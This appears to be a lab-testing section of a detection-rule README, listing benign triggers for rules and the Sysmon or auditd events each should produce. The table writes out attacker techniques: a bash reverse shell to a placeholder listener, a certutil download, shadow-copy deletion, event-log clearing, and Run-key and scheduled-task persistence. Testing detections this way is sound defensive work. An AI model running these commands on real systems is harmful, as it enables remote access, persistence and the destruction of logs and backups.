# Testing the rules in a lab

Run these **only in your own isolated lab VMs**. Each command is benign and exists to generate the telemetry a rule looks for. Collect logs with Sysmon (Windows) or auditd/Wazuh (Linux), then confirm the rule logic matches the event.

| Rule | Benign trigger | Expected event |
|------|----------------|----------------|
| Encoded PowerShell | `powershell -enc dwBoAG8AYQBtAGkA` (decodes to `whoami`) | Process creation, Sysmon EID 1 |
| Certutil download | `certutil -urlcache -f http://<your-lab-web-server>/test.txt test.txt` | Sysmon EID 1 |
| Schtasks user path | `schtasks /create /tn LabTest /tr C:\Users\Public\x.exe /sc once /st 23:59` then delete the task | Sysmon EID 1 |
| Office spawn shell | Lab-only test document with a harmless macro that runs `cmd /c whoami` | Sysmon EID 1 (parent = Office app) |
| Wevtutil clear | `wevtutil cl Application` on a disposable VM | Sysmon EID 1 |
| Run key user path | `reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v LabTest /d C:\Users\Public\x.exe` then remove it | Sysmon EID 13 |
| Vssadmin delete | `vssadmin delete shadows /for=C: /quiet` on a disposable VM with no needed snapshots | Sysmon EID 1 |
| Bash reverse shell | `bash -i >& /dev/tcp/<your-lab-listener>/4444 0>&1` against a listener you control | auditd execve or Wazuh command log |

After each test, record what you saw (screenshot or log excerpt) in a `evidence/` folder and tick the box in the README.
